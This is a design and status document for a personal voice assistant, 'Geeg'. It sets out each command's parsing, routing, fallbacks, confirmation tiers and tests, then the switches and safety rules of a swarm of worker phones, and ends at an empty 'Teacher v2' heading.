# Geeg commands: the logic behind each one

> The short list of what to say, grouped by what you want to do: [VOICE_COMMANDS.md](VOICE_COMMANDS.md). Update it whenever a command lands.

The rule (SPEC.md, "Command depth rule"): every command has these seven parts. Status says what is
built. Helpers named here live in `app.geeg.assist` and `app.geeg.playlist` (PR 2), off by default.

Shared by all commands:

- **Order of checks:** risky-action check (`RiskyAction`) → learned shortcut (`LearningLog`) →
  fixed rule table (`CommandParser` / `MusicRequest`) → model (router, which may write `CMD …`).
- **Tiers:** A does it now; B does it with a 10 s spoken undo; C reads it back and waits for a clear
  yes (calls, texts, mail, deletes, money, installs). Silence or a mishearing is a no.
- **Every run is logged** as worked / failed / corrected (`LearningLog`). Corrections become lessons;
  3 wins in a row make a shortcut; a failure or correction resets it. Shortcuts never skip tier C.
- **Spoken result:** one short sentence (`SpokenReply`); details stay on screen.

---

## How it works today (2026-12-16, checked against the code)

The sections below were written as the plan. Where they differ, this is what the app does now:

- **Order of checks** (`ToolRunner.handle`): an open yes/no question → the rule table (`ToolRules`) →
  films and the media server to the laptop app → a model-picked tool → the chat model.
- **Calls, texts, replies and forgetting a note** look up the person, message or note *first*. The
  read-back names the real match ("Reply to Alex Kim on Messages: …"), and the yes acts on exactly
  that one, even if a newer message arrives meanwhile. No match, or two matches, is said straight
  away with no yes/no question.
- **"Reply to Alex saying …"** goes to Alex's message. "Reply saying …" goes to the newest one.
- **A routine** that reaches a step needing a yes waits there, then carries on with its remaining
  steps after the yes. A "no" skips only that step. After 60 s with no answer nothing more runs.
- **"Go back"** presses the screen's Back key. "Previous" or "go back a song" is the music.
- **"When I'm home"** means the Wi-Fi network the laptop app was first reached on (`HomePlace`).
- **`LearningLog` is built but not called anywhere.** Runs are logged in the tool log (Memory →
  Tool log) and lessons come from the daily reflection instead. Learned shortcuts are not live.
- **No "I'm home" or "I'm leaving" routine is built in.** cfg makes them: do the steps, then say
  "save that as a routine called I'm home".

## 1. Ask a question (chat answer)

- **Reads:** anything that is not a command. Wake word and filler dropped (`QueryRewriter`).
- **Decides:** `SearchGate`: model first; web only for live/changing topics, an explicit "look it
  up", a 2026+ year, or when the model says it is unsure (one search then). Model = phase 2 router
  (phone first, laptop on home Wi-Fi, cloud only when asked by voice).
- **Source:** on-phone model; laptop model; web (phase 11); answer cache (`AnswerCache`, 5 min to 7 days).
- **Fallbacks:** phone model busy or missing → laptop if home → "I can't reach a model right now".
  Web fails → model answer with "I couldn't check online".
- **Needs yes:** no (tier A). Cloud models only when cfg says so by voice.
- **Learns:** corrections ("no, I meant…") become lessons in the prompt; repeated questions hit the cache.
- **Tests:** `SearchGateTest`, `QueryRewriterTest`, `AnswerCacheTest`, `SpokenReplyTest`.
- **Status:** model answers built (phase 1–2); search gate, rewrite, cache, spoken shaping built (off).

## 2. Play a song — `spotify.play <song>`

- **Reads:** "play X (by Y)". Model writes `CMD spotify.play X Y`; `CommandParser` checks it.
- **Decides:** on the phone: Spotify app via search intent + media controls (plan I); otherwise
  the laptop's `spotify-play` (iPhone).
- **Source:** Spotify app on the N30; fallback laptop hub → iPhone Spotify.
- **Fallbacks:** no exact match → plays the top result and says which; iPhone app asleep → "Open
  Spotify on your iPhone"; not on home Wi-Fi → phone Spotify only.
- **Needs yes:** no (A).
- **Learns:** `TasteProfile` ASKED (+2) for the artist and track; a skip in the first 30 s is −1.5.
- **Tests:** `CommandParserTest`, `CommandingRouterTest`; taste in `PlaylistTest`.
- **Status:** laptop path built (phase 1); phone path planned (phase 9).

## 3. Queue songs — "queue up some chill R&B" (new)

- **Reads:** `MusicRequest.parse`: mode QUEUE, the vibe ("chill R&B", "like Redbone", "my usual"
  for "these"), count: **10 by default**, a number if said ("queue 5…"), "a couple" = 3, "a few" = 5,
  "a bunch" = 15, at most 100.
- **Decides:** the model gets the vibe plus `TasteProfile.topArtists()` and returns ~2× the count of
  song ideas as JSON (title, artist). `PlaylistPlanner.plan(skipRecentlyPlayed = true)` drops banned,
  recently skipped, **just heard (last 100)**, duplicates, and more than 3 per artist, and mixes ~30%
  new artists among favourites.
- **Source:** Spotify Web API search (`/search?type=track`), `bestMatch` picks the real recording
  (right artist, exact title first, no karaoke/cover/live/remix unless asked), then
  `POST /me/player/queue` per song.
- **Fallbacks:** nothing playing → start the first song with `PUT /me/player/play` on the N30, then
  queue the rest. No active device (app asleep or closed) → open Spotify on the phone, wait up to
  5 s for the device to appear, retry once; still none → "Spotify isn't open, want me to open it?"
  A song not found → skip it and take the next idea; fewer than half found → say how many made it.
  Network or 429 → stop, say how many were queued.
- **Needs yes:** no (A); a queue of more than 30 asks once.
- **Learns:** each queued song played to the end = PLAYED (+1), skipped early = SKIPPED (−1.5),
  "never play this" = BANNED. "More like this" while one plays = ASKED for that artist.
- **Tests:** `MusicRequestTest`, `QueueRepeatTest`, `PlaylistTest`. Spotify calls get a fake client.
- **Status:** request reading, taste and planning built (off). Spotify connection not built.

## 4. Make a playlist — "make me a playlist of 90s hip hop called Gym" (new)

- **Reads:** `MusicRequest` mode PLAYLIST, vibe, **25 songs by default**, name if "called/named …"
  (else "Geeg: <vibe>").
- **Decides:** same as the queue, without the "just heard" filter (a playlist may hold favourites).
- **Source:** Spotify Web API: search each song, `POST /me/playlists` (private), then add tracks in
  batches of 100.
- **Fallbacks:** a playlist with that name exists → add to it or make "Gym 2" (asks which); songs not
  found are replaced from spare ideas; token expired → refresh once, then ask cfg to sign in again.
- **Needs yes:** creating is A (private, can be deleted); **deleting or making it public is C**.
- **Learns:** the taste memory is **seeded once** from Liked Songs (LIKED +3) and top artists
  (TOP_ARTIST +4), then updated from plays, skips and asks; scores fade with a 60-day half-life,
  bans never fade.
- **Tests:** as for the queue, plus a fake playlist client.
- **Status:** logic built (off). **Not connected to cfg's Spotify yet**: needs a Spotify app (client
  id, PKCE sign-in on the phone, scopes `user-library-read user-top-read user-read-playback-state
  user-modify-playback-state playlist-modify-private`), with cfg's yes.

## 5. Film on the TV — `movie.play`, pause, resume, stop, skip, back, restart, mute, volume, random, next

- **Reads:** model writes one `CMD movie.*` line; `CommandParser` accepts only the fixed list, volume 0–100.
- **Decides:** fixed command → laptop hub → `movie-play` (Apple TV via Jellyfin/Moonfin).
- **Source:** Jellyfin library on the laptop.
- **Fallbacks:** not on home Wi-Fi → "That needs the laptop"; no token → "Add the laptop's token";
  title not found → the hub's closest matches read out, cfg picks one; laptop asleep → Wake-on-LAN once (phase 6).
- **Needs yes:** no (A). Never deletes Jellyfin items.
- **Learns:** "put on Alien" → which film it played, after 3 wins it's a shortcut; "no, the 1979 one" is a lesson.
- **Tests:** `CommandParserTest`, `CommandingRouterTest`, hub tests in `laptop/geeg-hub`.
- **Status:** built (phase 1).

## 6. Phone controls — Wi-Fi, brightness, volume, open/close apps (phase 5/9)

- **Reads:** rule table first ("wifi off", "brightness 40", "open Maps"); model only if no rule fits.
- **Decides:** normal Android API where one exists; root (`RootShell`, fixed commands only) where not.
- **Source:** the phone. App names → installed apps list, fuzzy match.
- **Fallbacks:** root lost after an update → open the system panel; two apps match → ask which (one question).
- **Needs yes:** Wi-Fi off is B (it can cut Geeg off the laptop); others A.
- **Learns:** nicknames for apps ("the bank app" → which app) after one correction.
- **Tests:** rule table and fuzzy app match on the JVM; root calls with a fake shell.
- **Status:** planned.

## 7. Calls and texts (phase 9)

- **Reads:** "call mom", "text Sam I'm late".
- **Decides:** contact match (exact → nickname learned → fuzzy); two matches → ask which.
- **Source:** phone contacts.
- **Fallbacks:** no match → "I don't have a Sam"; no signal → say so.
- **Needs yes:** **always C**: "Just to check: text Sam 'I'm late'. Yes or no?" Shortcuts never skip it.
- **Learns:** "mom" → which contact, after a confirmed call.
- **Tests:** `RiskyActionTest`; contact matcher with fake contacts.
- **Status:** confirmation logic built (off); calls/texts planned.

## 8. Notifications read out and replies (phases 5, 14)

- **Reads:** "read my notifications", "reply to that".
- **Decides:** newest first, block list skipped, grouped by app.
- **Source:** `NotificationListenerService`.
- **Fallbacks:** listener off → turn it on by root once, or show how.
- **Needs yes:** replies to people **C**; reading is A.
- **Learns:** apps cfg always says "skip" for go on the block list after asking once.
- **Tests:** ordering, block list, reply confirmation.
- **Status:** planned.

## 9. Calendar and Gmail (phase 8)

- **Reads:** "what's on today", "any mail from X", "reply yes to that".
- **Decides:** read and summarise in 1–2 sentences, details on screen.
- **Source:** Google Calendar and Gmail APIs.
- **Fallbacks:** sign-in expired → say so, no retry loop.
- **Needs yes:** sending, accepting invites, deleting: **C**.
- **Learns:** who matters (people cfg asks about) ranks first in summaries.
- **Tests:** summariser with fixture data; confirmation.
- **Status:** planned.

## 10. Laptop hand-off — open programs, HomeHub status, Claude Code (phases 6, 10)

- **Reads:** "open RegiBot on the laptop", "is Jellyfin up", "ask Claude Code to …".
- **Decides:** allow-list only; a new program is added by voice and confirmed once with its path.
- **Source:** geeg-hub on 192.168.1.7, home Wi-Fi only.
- **Fallbacks:** laptop asleep → Wake-on-LAN once; not home → say so.
- **Needs yes:** adding to the allow-list C; running an allowed program A; Claude Code tasks B.
- **Learns:** program nicknames.
- **Tests:** hub allow-list tests (`test_geeg_hub.py`).
- **Status:** movie and Spotify built; the rest planned.

## 11. Memory recall — "what did I decide about X?" (plan B, phase 7)

- **Reads:** questions about the past.
- **Decides:** phone SQLite memory (FTS) first; top 3 snippets into the prompt.
- **Source:** on-phone memory; lessons from `LearningLog`.
- **Fallbacks:** nothing found → says so, never invents.
- **Needs yes:** forgetting a memory or wiping is C.
- **Learns:** what cfg asks to remember; "what I learned" view lists it.
- **Tests:** retrieval ranking with fixtures.
- **Status:** planned; `LearningLog` built (off).

### 11c. Forget also hides old chat lines (Dec 16, cfg chose "Hide them")

- **Reads:** "forget about the garage code" (tier C: read back, then yes).
- **Decides:** the note is deleted as before. A fingerprint of its key words (hashes only, `mind/Forgotten.kt`, `files/forgotten.txt`) is kept; chat lines holding all those words are hidden: named in "hide" on POST /mind/chats, sent as "[forgotten]" from then on, and dropped from search matches on the phone.
- **Source:** the phone's notes and chat history.
- **Fallbacks:** laptop away → hidden on the phone at once, the laptop is told on the next sync.
- **Needs yes:** the forget itself (unchanged). Hiding erases nothing; deleting `files/forgotten.txt` undoes it.
- **Learns:** nothing.
- **Tests:** `LaptopRecallTest.whatCfgHadGeegForgetIsHiddenFromTheLaptopsCopyButNotErased`.
- **Status:** coded, not built or installed. Geeg says: "I won't bring it up from our old chats either; the chat history itself isn't erased."

### 11b. Code tools and the self-check (Dec 16)

- **Reads:** "what day is 45 days from now", "what's the date 2 weeks before Christmas", "what day of the week is March 3", "how many r's are in strawberry", "how many words in …".
- **Decides:** rule table → `time.date_math` or `text.count` (`tools/CodeTools.kt`); the model is never asked. Tool calls the model does pick are now held to the group's GBNF grammar (`LocalEngine.chatGrammar`), so the reply is always a valid call or "none".
- **Source:** the phone's clock; the text itself.
- **Fallbacks:** a date that can't be read → the other rules or the model.
- **Needs yes:** nothing.
- **Learns:** nothing.
- **Self-check:** before cfg reads a phone-model chat answer, every sum in it ("12 x 7 = 74", "15% of 80 is 14") is worked out again by `Calculator` and a wrong result is replaced (`SelfCheck.fix`). Not in calls, where the answer is spoken as it is written.
- **Harder questions:** `ThinkingPolicy` marks them; only then is the model told to work in two or three short steps. Never in a call.
- **Tests:** `CodeToolsTest`.
- **Status:** coded, not built or installed.

### 11a. Question sorter and the deeper look — "look further" (Dec 16)

- **Reads:** every chat or call turn that reaches the phone model, with "Projects and memory" and "Smart conversation" on.
- **Decides:** rules only (`LaptopRecall.sort`): no look-up for commands, sums and small talk; a quick look (best 2 matches, 200 characters) for questions about cfg's own things; a deep look (best 3, two at 450 characters) for decisions, dates and history. After the search a quick look still turns deep when the best match only just counts, three matches are within 0.05, or the best note would be cut off (`depthFor`). "Look further", "dig deeper", "are you sure?" look again, deeply, into the last memory question. In chat, an answer that says Geeg doesn't know after a quick look gets one deeper look before cfg sees it. Never more than one deeper look.
- **Source:** the laptop's `/mind/search` (2 s limit); the phone's own keyword matches always stay.
- **Fallbacks:** laptop away or slow → the phone's keyword matches only; no matches → says so.
- **Needs yes:** nothing (reads only).
- **Learns:** nothing.
- **Tests:** `LaptopRecallTest` (sorter, depth, sizes, phrases), `MindTest.geegLooksDeeperByItselfAndWhenAsked`.
- **Status:** coded, not built or installed. In a call Geeg says "Let me look further." first.

## 12. Live voice call (phase 12, other thread)

Turn-taking, barge-in and end-of-speech timing belong there. It reuses `SpokenReply`,
`ConversationStyle` (one clarifying question at most, length matching) and `RiskyAction`.

## 13. Morning briefing, "where was I" (phases 13, 15)

- **Decides:** fixed order (weather, day, events), each item 1 sentence; skips empty items.
- **Source:** weather web (cached 30 min), calendar, Pokémon GO events.
- **Fallbacks:** an item fails → skip it and say "no weather today".
- **Needs yes:** no.
- **Learns:** items cfg says "skip" for drop off after asking once.
- **Status:** planned.

## 14. Phone or laptop: where a task runs (new)

- **Reads:** `TaskPlacement.classify`: kind of job from the words (build/code, research, plan, media,
  script, open app, phone setting, quick answer; offline when there is no network). "Open the app" is
  opening an app, but "build an app" is a build.
- **Decides:** `TaskPlacement.place`. Light jobs stay on the phone and heavy ones go to the laptop.
  What `RoutingMemory` learned comes before the defaults, and low battery moves light model work to
  the laptop when it can be reached.
- **Source:** phone model, Termux or Android for phone jobs. For laptop jobs it is geeg-hub on
  192.168.1.7, the laptop model on :8091, and Claude Code in an allow-listed folder.
- **Fallbacks:** laptop off → builds and media jobs are queued (`LaptopQueue`), with Wake-on-LAN once
  when home. Thinking and research → a short phone version ("say 'do the full one later' to queue it").
  A queued task older than 24 h is dropped and cfg is told.
- **Needs yes:** unchanged by placement. A queued risky task asks again when it runs. A new Termux
  script is shown and needs a yes once, and after that the saved script runs without asking.
- **Learns:** corrections count ±2, failures ±1, and a net 2 flips the default for that kind of job.
  This shows in "what I learned" and can be wiped.
- **Results:** a one-line spoken result. The full output goes on screen, or into a notification for
  long laptop jobs (build done, APK path, research report).
- **Tests:** `TaskPlacementTest` (classify, place, laptop off, low battery, learning, queue).
- **Status:** logic built (off); not wired into the chat or the call yet.

### Termux on the phone (option)

Small scripts (rename files, batch tasks, quick Python) can run on the N30 through Termux's
`RUN_COMMAND` intent. That needs Termux from F-Droid, `allow-external-apps=true` and Geeg holding
`com.termux.permission.RUN_COMMAND`. Scripts live in one folder Geeg owns, and model-written code
never runs unseen. App builds stay on the laptop, because Gradle and the Android SDK are too heavy for
the phone. Installing Termux needs cfg's yes.

**Phone only for now (cfg, 2026-12-15):** until cfg says to expand, `phoneOnly` is on. Light jobs
run on the phone, heavy ones get the phone's lighter version ("the laptop isn't set up for Geeg
yet"), and nothing is queued for the laptop.

## 15. Media through the laptop app: films, music and HomeHub by voice (finish plan step 3, item 9)

Said to Geeg on the N30 (call, chat, power button, "Hey Geeg") or typed in the Desktop. The phone hands the words to
the laptop app; `laptop/swarm/media.py` does the rest without a model, so the answer is one spoken sentence in a
second or two. The command names are the same fixed list as sections 2 and 5 (`spotify.play`, `movie.*`).

- **Reads:** a fixed rule table (`media.parse`), no model:
  - film: "play the movie X", "watch X", "put X on the TV" → `movie.play X`; "pause/resume/stop the movie",
    "skip (ahead) [90 seconds | 5 minutes]", "go back [30 seconds]", "restart the movie", "mute/unmute the TV",
    "TV volume 40", "play a random movie", "next episode [of X]", "what's playing (on the TV)" → `movie.now`.
  - music: "play X by Y", "play the song X", "play X on Spotify", "listen to X" → `spotify.play X Y`.
  - a bare "play X" is music unless it says movie, film, watch or TV.
  - HomeHub: "is the media server up", "is Jellyfin running" → `hub.status`; "what's new (on the server)",
    "what was I watching", "continue watching", "what should I watch" → `hub.home`.
- **Decides:** the hub routes it as tool `media`. `movie.*` runs `py -I C:\Tools\movie-play\movie.py …`,
  `spotify.play` runs the tool's own Python with `play.py …`: fixed argument lists, never a shell, hidden, with a
  time limit (200 s for a film to really start, 45 s for the rest). `hub.*` are GETs to HomeHub on
  `127.0.0.1:8080` (`/api/status`, `/api/jellyfin/home`).
- **Source:** Jellyfin through movie-play (Apple TV with Moonfin open), Spotify through spotify-play (the iPhone),
  HomeHub's own status pages.
- **Fallbacks:** the tool's own sentence is passed on in plain words: Moonfin not open → "Open Moonfin on the Apple
  TV first"; more than one film → the matches are read out and cfg picks; a show, not a film → says so and offers
  "next episode of X"; iPhone asleep → "Open Spotify on your iPhone"; Spotify needs a new login → says so (never
  opens a browser by itself: the time limit ends it); HomeHub not running → "The media server isn't running".
- **Needs yes:** no (A): only play controls and reads. Nothing here can start, stop or change HomeHub's services,
  downloads or files, and nothing deletes a Jellyfin item: those routes are not in the table.
- **Learns:** every run is in the hub log (worked or failed, seconds). Suggestions: when cfg asks what to watch, or
  opens a chat in the evening, Geeg may offer one line from HomeHub ("You're 40 minutes into Alien. Resume it?",
  "New on the server: Dune"). Switch "Suggest from my media" in Settings turns it off; at most one suggestion, and
  never during another task.
- **Tests:** `test_media.py` (rule table, fixed argument lists, time limits, HomeHub answers, suggestions, the
  `/commands` and `/v1` paths).
- **Status:** built on the laptop (Dec 16). "Queue up" and playlists (sections 3 and 4) still need the Spotify
  account link and are not part of this.

## 16. Swarm workers: switches and safety rules (`worker.status`, `worker.<name> on, off`)

The worker phones' switches (docs/SWARM_WORKER_DESIGN.md section 7). Every switch is **off** on a fresh database
(`web_mode` is `enforce`), lives in the coordinator's `hub_settings` table and is listed in one registry,
`laptop/swarm/switches.py`. Each later build step adds its own line here and in the registry in the same change.

- **Reads:** a switch command from the table below (`worker.profile on`, `web.on`, `web.mode report`, ...), sent
  as `POST /agent/settings {"command": "worker.profile on"}` or as `{"worker_profile": "on"}`; `worker.status` is
  `GET /agent/settings` (every switch with its value, plus `quiet_hours` and `overnight_hours`).
- **Decides:** `switches.parse_command` maps the command to its switch and checks the value (on/off; `web_mode`
  enforce/report); anything else is refused with 400. Phone-side switches that are on ride in the job packet's
  `switches` field; the others are read on the laptop.
- **Source:** the coordinator (`coordinator.py`, `agent_hub.py`).
- **Fallbacks:** an unknown switch or a bad value changes nothing (400). The database missing a switch reads its
  default (off).
- **Needs yes:** admin token only. `POST /agent/settings` takes only the laptop-side admin token in
  `C:\Geeg\admin.token` (one line, 24+ characters, never sent to a phone, not the swarm token every laptop client
  holds); with no such file every change is refused (403) until cfg writes one. A worker phone's token gets 403 on
  `GET` and `POST`; the coordinator's own token and every other laptop client token get 403 on `POST` (they may
  `GET`).
- **Learns:** nothing; the switches are cfg's.
- **Tests:** `test_swarm_safety.py` (every switch off on a fresh DB, commands parse back, this table lists every
  switch, the admin token), `test_coordinator.py`.
- **Status:** built (design step 1). Only `practice` acts today; the others are read by their own steps when
  those land.

| Switch | Default | Command | What it turns on |
|---|---|---|---|
| `worker_profile` | off | `worker.profile on, off` | no-persona system lines, contracts, vendor sampling, watchdog, time budget, no self-written memory |
| `worker_codepipe` | off | `worker.codepipe on, off` | second draw if time, ruff, own-test selection, repair rule, k arms |
| `worker_think` | off | `worker.think on, off` | the thinking arm (D7) |
| `worker_props` | off | `worker.props on, off` | hidden properties in grading; property names in prompts |
| `worker_sc_gate` | off | `worker.vote on, off` | gated vote for reasoning |
| `worker_xmodel_vote` | off | `worker.xvote on, off` | cross-model agreement at level 3+ |
| `worker_unsure` | off | `worker.unsure on, off` | "unsure" result and its scoring |
| `worker_grammar` | off | `worker.grammar on, off` | json_schema for research and check |
| `worker_sandbox` | off | `worker.sandbox on, off` | job runner, job uid, limits (off: today's run_python, and no practice or autoloop code jobs) |
| `worker_netlock` | off | `worker.netlock on, off` | Termux and job uid firewall chain (cfg's yes first) |
| `worker_docs` | off | `worker.docs on, off` | offline docs tool |
| `worker_web` | off | `web.on, web.off, web.status, web.log <phone>` | webgate for practice and autoloop lanes |
| `web_real` | off | `web.real on, off` | webgate for real and split lanes, query built on the laptop |
| `web_mode` | enforce | `web.mode enforce, report` | report adds tuning notes; still refuses; hard rules never change |
| `web_searxng` | off | `web.searxng on, off` | SearXNG as a source |
| `worker_practice` | off | `worker.practice on, off` | idle phones may ask for practice sets |
| `teacher_diag` | off | `teacher.diag on, off` | clustered packets, teacher_verdict.v1, teacher_cases.v1 (TEACHER=claude, TEACHER_FALLBACK=none) (step 18: see "Teacher v2" below) |
| `lesson_votes` | off | `lessons.votes on, off` | lesson.v2 lessons ride in train job packets (`lessons`), and their importance counts and retirement move by those jobs' code-checked outcomes (step 18: see "Teacher v2" below) |
| `case_gen` | off | `cases.gen on, off` | teacher and case_writer may add train cases (step 18: the teacher's cases; see "Teacher v2" below) |
| `scorecard_ts` | off | `scorecard.ts on, off` | Thompson, pooled cells, utility (step 15: see "Scorecard v2" below) |
| `skill_lib` | off | `skills.on, skills.off` | verified helper library |
| `gepa_tune` | off | `tune.gepa on, off` | prompt_tuner candidates |
| `worker_spec_ngram` | off | `worker.spec on, off` | llama-server n-gram speculation |
| `worker_shell_task` | off | `worker.shell on, off` | plain, non-root shell_task for cfg's own device tests; never chosen by the model |
| `train_log` | off | `trainlog.on, trainlog.off` | training-ready records (step 23: see "train_log" below) |
| `practice` | off | `practice on, off` | the old 11-case practice lane (changed to off) |

Rules, not switches (always on, no command turns them off):

- **Shared power gate** (`waves.SharedGate`, `C:\Geeg\gate\leases.json` under an OS lock on `leases.lock`, grants
  in `gate.log`): at most 3 phones working across every process, a start at least 20 s after the last, at most one
  of P1/P2/P4, a phone the heat guard has `cooling` or the battery watch has low or flagged (the coordinator's
  `workers` table, read by every process) gets no start, and no new start while heavy.lock is held (in the
  coordinator by anyone, itself included; in a runner by another process). A lease lasts 240 s unless renewed; an
  expired one frees its slot and the hub re-queues that job once (then it stays `lost`); a job the privacy gate
  refuses, or one re-queued after 15 silent minutes, gives its lease back at once. The agent hub and the `/tasks`
  chat dispatcher never wait for a lease (one gate object, holders `hub` and `dispatcher`); the split scheduler,
  autoloop (through the scheduler), workerbake, testfarm and evalfarm wait in `waves.Gate`, which holds a lease.
- **MAX_BUSY 3** (`GEEG_MAX_BUSY` may lower it, for tests; it is never above the gate's 3).
- **Held-out and select guards** (`split/heldout.py`, design 3.8 guards 1 to 6): the ids files
  (`evalloop/bank/worker/heldout.ids`, `final.ids`, `select.ids`, and evalloop's `heldout.json`) win over any case
  body, and are read again at use whenever one of them changes (a running coordinator protects a task whose id is
  listed later; the stored split is brought up to date before any SQL view); every id key of a task's extra (`id`,
  `case`, `case_id`, `suite`) is checked and the strongest split wins; the hub decides a job's
  split from its own record, never from a result body. Held-out and select jobs never reach the teacher, the
  diagnosis packets, the prompt tuner or log triage; they, practice, autoloop and tainted jobs neither read nor
  write the shared pool (`memory_off`); scorecard and proven views count train runs only.
- **Privacy gate on the teacher's Claude path**: `privacy.gate` on every message list before it leaves; a refused
  job is marked done with no lessons and never sent.
- **Practice lane** (`practice`): off by default; when on it sends only cases the laptop grades by a known answer,
  never hidden tests and never a held-out or select case.

### Worker contracts (`py worker_schemas.py [FILE.json ...]`; design step 3)

The JSON contracts of design section 4 in one module, `laptop/swarm/worker_schemas.py`: `worker_job.v1`,
`worker_result.v1`, `selftest_case.v1`, `diag_packet.v1`, `teacher_verdict.v1`, `teacher_cases.v1`, `proxy_log.v1`,
`lesson.v2`. No switch: nothing reads it yet; later steps call `worker_schemas.check(doc, guard)` (and
`worker_grammar`, already listed above and still off, uses these schemas for research and check answers).

- **Reads:** with no arguments, checks every schema's own example and that each schema is in the subset llama.cpp's
  json-schema-to-grammar converts whole; with files (one JSON object, a list, or JSON lines), checks each document
  against the schema its `schema` field names. Exit code 1 when anything fails.
- **Decides:** a schema with `$ref` (or `$defs`, `definitions`) or a keyword the converter would drop
  (`patternProperties`, `allOf`, `not`, `uniqueItems`, `multipleOf`, minimum/maximum on non-integers, an unanchored
  pattern, ...) is refused. A `worker_job.v1` carrying `split`, `expect`, `tests_hidden`, hidden tests or hidden
  properties, held-out marks or a reference is refused, at the top level, under `extra` (the phone reads fields in
  either place) or deeper. Heldout, practice and autoloop jobs must set `memory_off`; with the held-out guard
  (`split/heldout.py`; the ids files win over any body) a held-out or select case must set `memory_off` and never
  rides the practice or autoloop lane. `diag_packet.v1` is train-only, `gate:pass`, at most 4 examples, drafts cut to
  1,500 characters, quoted web spans at most 200, and holds no 30-character run of a protected prompt.
  `teacher_verdict.v1` takes ADD or EDIT only, at most 3 lessons of 200 characters. A result's `answer` holds the
  chosen fenced block; a `split` in a result body is never read.
- **Source:** design section 4; this module. **Fallbacks:** none (a refused document is refused).
- **Needs yes:** no. **Learns:** nothing.
- **Tests:** `test_worker_schemas.py`, which runs every schema through llama.cpp's own converter
  (`examples/json_schema_to_grammar.py`, vendored unchanged at tag b6984 in `laptop/swarm/vendor/llama_cpp/`, MIT;
  a missing converter fails the test). `GEEG_LLAMA_SCHEMA_CONVERTER` points it at another copy (the phone build's).
- **Status:** built (design step 3).

### Lesson pool migration v1 to v2 (`py lessonpool.py migrate [--dry] [--pool DB] [--phone P3=FILE ...] [--no-pool]`, `verify`, `status`; design step 6)

Moves today's lessons (work-memory items of kind `lesson`: the shared pool in the coordinator's `swarm.db` and
copies of each phone's `~/geeg/work_memory.db`) to `lesson.v2` records in a new `lessons_v2` table. No model is
involved. No switch: nothing reads `lessons_v2` yet (later steps do), and the v1 pool keeps working as before.

- **Reads:** the v1 `work_memory` tables, read-only (phone files are copies taken in a deploy window; this command
  never talks to a phone); `agent_tasks` for a lesson whose evidence is `task N`; the held-out guard
  (`split/heldout.py`: `evalloop/bank/worker/heldout.ids`, `final.ids`, `select.ids` win over any body); the deny
  list.
- **Decides:** a lesson of 200 characters or less moves with its text unchanged, as `trial`, importance 2, helped 0,
  hurt 0, origin `migrated:v1` (v1 states and counts are not carried over; every migrated lesson is on trial). A
  longer one is archived and marked `retired` (reason `too_long`), and only those are listed for the teacher to
  rewrite later. A lesson holding a 30-character run of a held-out or select prompt, or taught from a held-out or
  select task, is archived as `retired` (reason `heldout`); one the privacy screen refuses, as `retired` (reason
  `personal`); neither ever goes to the teacher. The same v1 id from several places, or the same text for the same
  kind and family, becomes one v2 lesson. Every original (source, v1 id) is archived in `lesson_v1_archive` with
  its full v1 row and outcome; `lesson_v1_map` holds one outcome per v1 id. Nothing is deleted anywhere.
- **Fallbacks:** running it again moves only lessons not yet archived. `--dry` does the same work in a transaction
  and rolls it back (writes nothing). If the count and id check finds a problem, the whole run is rolled back and
  the command exits 1.
- **Source:** design 3.7 and 4.7; `laptop/swarm/lessonpool.py`.
- **Needs yes:** no. **Learns:** nothing.
- **Tests:** `test_lessonpool.py` (no lesson lost or duplicated by count and id, every migrated lesson `trial` and
  valid `lesson.v2`, the archive holds every original, idempotent, `--dry` writes nothing, v1 files only read).
- **Status:** built (design step 6).

### Scorecard v2 (`scorecard.ts on, off`; `py scorecard2.py picks|view|versions|archive|rollback VERSION|unpin|replay FILE|export FILE`; design step 15)

How the hub picks a job's template arm and what `GET /agent/scorecard` shows (design 3.9, D18, D19). Behind the
`scorecard_ts` switch, **off** by default: off, the hub keeps today's per-phone scorecard and rule (best verified
rate, then fastest; 1 in 10 tries another). Code: `laptop/swarm/scorecard2.py`, called from `agent_hub.py`.

- **Reads:** `agent_logs` joined to the hub's own `agent_tasks` record; `template_hints`; `lessons_v2` (when it
  exists); the held-out guard (`split/heldout.py`: the ids files win over any case body). A result body's own
  `split` is never read; a log with no task record is left out.
- **Decides:** runs are pooled into cells of model + quant + SoC class (P1 to P4 OnePlus SD835, P5 and P6 Moto,
  P7 and P8 Pixel) + kind, with the template arm inside; per-phone counts are for display only. Each job's arm is
  one Thompson draw on Beta(pass+1, fail+1) over at most 2 arms per kind (the incumbent and one challenger, the
  first queued arm with under 16 runs; the rest wait); draws within 0.05 of the best are broken by mean utility
  (0.5 x pass + 0.25 x (1 - seconds/180) + 0.25 x (1 - tokens_out/budget), budget = max_tokens x k used, halved
  on timeout). `preempted` and `memguard` runs are left out. A cell's "best" needs 8 runs or more: an arm under 8
  runs is never best, and a cell with none says "too few". Held-out rows (stored split, ids files, lane `heldout` on
  the task or the log) never reach a pick; select rows count for picks (laptop code only); the view (`GET
  /agent/scorecard` while on, and `py scorecard2.py view`) is train-only.
- **Archive and rollback:** every change is archived by itself: teacher v1 and v2 after they write a hint or a
  lesson, a lesson vote that retires a lesson, and (switch on) the hub at most hourly from results as picks move;
  `py scorecard2.py archive [--note TEXT]` does it by hand. A version is the template set (hints with their active
  flags, picks per cell, active arms, pins) in `template_versions` and the lesson states and texts in
  `lesson_sets`; an unchanged set keeps its version. `py scorecard2.py rollback VERSION` puts that version's hint
  flags (a deleted hint is added back; later hints are switched off, never deleted), lesson states and texts (a
  lesson added later is retired) and picks back, pins the picks in
  `scorecard_pins` (the hub then uses a pinned arm while it is still an option), and archives the result as a new
  version. `py scorecard2.py unpin` frees the pins. `--db` defaults to `GEEG_SWARM_DB` or `C:\Geeg\swarm.db`.
- **Replay:** `py scorecard2.py export FILE.jsonl [--days 30]` writes that export from the coordinator's database
  (read-only; every split is written, the replay drops held-out rows; the file stays on the laptop), and
  `py scorecard2.py replay FILE.jsonl [--seed N] [--days 30]` reads it into an in-memory database and prints the
  picks; nothing else is written. `py scorecard2.py picks --days 30` gives the same window straight from the
  database.
- **Fallbacks:** switch off, or a pin that is no longer an option: today's rule, or the Thompson draw.
- **Needs yes:** no (the switch is cfg's). **Learns:** the picks, from train and select runs only.
- **Tests:** `test_scorecard2.py` (replayed fixture month: the top pick per cell is the same for different seeds;
  nothing best under 8 runs; 200 held-out rows of five kinds change no pick, and would flip one if let in; a
  held-out id listed later is kept out; at most 2 arms per kind; rollback restores hints, lesson states and picks;
  switch off is today's scorecard).
- **Status:** built (design step 15); off.

### Teacher v2 (`teacher.diag on, off`, `cases.gen on, off`, `lessons.votes on, off`; `py teacher2.py status|run|log [N] [--db DB]`; design step 18)

